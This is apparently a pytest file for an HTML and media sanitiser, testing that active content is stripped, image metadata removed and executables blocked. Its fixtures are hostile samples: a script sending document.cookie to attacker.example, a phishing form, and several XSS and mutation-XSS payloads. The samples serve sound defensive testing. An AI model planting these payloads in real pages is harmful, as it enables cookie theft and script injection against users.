import io
import pytest
from PIL import Image
from cdr_worker import cdr_disarm_html, extract_forensic_iocs, load_known_bad_hashes
from media_cdr import MediaCDRProcessor

HOSTILE = """<html><body><h1>Intel</h1>
<script>window.location='http://attacker.example/steal?c='+document.cookie</script><script src="http://c2.example/m.js"></script>
<iframe src="javascript:alert(1)">IFRAME_TEXT</iframe><object data="x.swf"></object><embed src="x.pdf">
<form action="http://phish.example/login"><input name=pw value=secret><button>Submit</button></form>
<svg><a href="javascript:alert(2)"><circle/></a></svg><a href="javascript:doEvil()">link text</a>
<img src=x onerror=alert(1)><p onclick="evil()" onmouseover="beacon()">Legit report</p>
<noscript>NOSCRIPT_TEXT</noscript><!-- comment payload --><style>body{background:url(http://t.example/p)}</style>
<p>wallet 1BoatSLRHtKNngkdXEeobR76b53LETtpyT</p></body></html>"""


def test_active_content_removed():
    out = cdr_disarm_html(HOSTILE).lower()
    for bad in ("<script", "<iframe", "<object", "<embed", "<form", "<svg", "<img", "<style", "javascript:", "steal?c", "onerror", "onclick",
                "onmouseover", "iframe_text", "noscript_text", "comment payload", "t.example/p", "attacker.example", "http://"):
        assert bad not in out, bad
    assert "legit report" in out
    assert "1BoatSLRHtKNngkdXEeobR76b53LETtpyT" in cdr_disarm_html(HOSTILE)


@pytest.mark.parametrize("payload", [
    "&lt;script&gt;alert(1)&lt;/script&gt;",                      # entity-encoded markup must not come back as live markup
    "<p>x<script>alert(1)</script>",
    "<math><mi//xlink:href=\"data:x,<script>alert(1)</script>\">",
    "<svg><script>alert(1)</script></svg>",
    "<<script>alert(1);//<</script>",
    "<a href='jav&#x61;script:alert(1)'>x</a>",
])
def test_mutation_xss_corpus_yields_no_markup(payload):
    out = cdr_disarm_html(payload)
    assert "<" not in out and ">" not in out


def test_underscores_in_iocs_survive_markdown():
    out = cdr_disarm_html("<p>contact fintech_leaks@proton.me now</p>")
    assert "fintech_leaks@proton.me" in out and "\\_" not in out


def test_image_reencode_strips_metadata_and_bombs_rejected():
    buf = io.BytesIO()
    img = Image.new("RGB", (64, 64), (255, 0, 0))
    ex = img.getexif()
    ex[0x010e] = "SECRET_LOCATION"
    img.save(buf, format="JPEG", exif=ex)
    res = MediaCDRProcessor.disarm_image(buf.getvalue(), output_format="WEBP")
    assert res["status"] == "DISARMED_OK" and b"SECRET_LOCATION" not in res["disarmed_bytes"]
    assert MediaCDRProcessor.disarm_image(b"not an image at all")["status"] != "DISARMED_OK"
    assert MediaCDRProcessor.disarm_image(b"\x00" * (11 * 1024 * 1024))["status"] == "BLOCKED_TOO_LARGE"


def test_binary_inspection():
    assert MediaCDRProcessor.inspect_and_filter_binary(b"MZ\x90\x00" + b"\0" * 64, "a.exe")["status"] == "BLOCKED"
    assert MediaCDRProcessor.inspect_and_filter_binary(b"\x7fELF\x02" + b"\0" * 64, "a")["detected_type"] == "LINUX_ELF_BINARY"


def test_ioc_extraction():
    t = ("p53lf57qovyuvwsc6xnrppyply3vtqm7l6pcobkmyqsiofyeznfu5uqd.onion bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq "
         "44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otRMVJM324nE4PguMohSu92ahnoMWdPtTE55A3s3PwbVsm31u36Lj a@b.org "
         "5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8 CVE-2024-12345")
    assert {"domain_onion", "wallet_btc", "wallet_xmr", "email", "sha256", "cve"} <= {i["type"] for i in extract_forensic_iocs(t)}


def test_hashlist_loader_validates_entries(tmp_path, monkeypatch):
    f = tmp_path / "h.txt"
    f.write_text("# c\n" + "a" * 64 + "\nnot-a-hash\n" + "B" * 64 + " # trailing\n")
    monkeypatch.setenv("ARGON_HASHLIST_PATH", str(f))
    assert load_known_bad_hashes() == {"a" * 64, "b" * 64}
    monkeypatch.delenv("ARGON_HASHLIST_PATH")
    assert load_known_bad_hashes() == set()          # empty by default: no fake "known-bad" strings
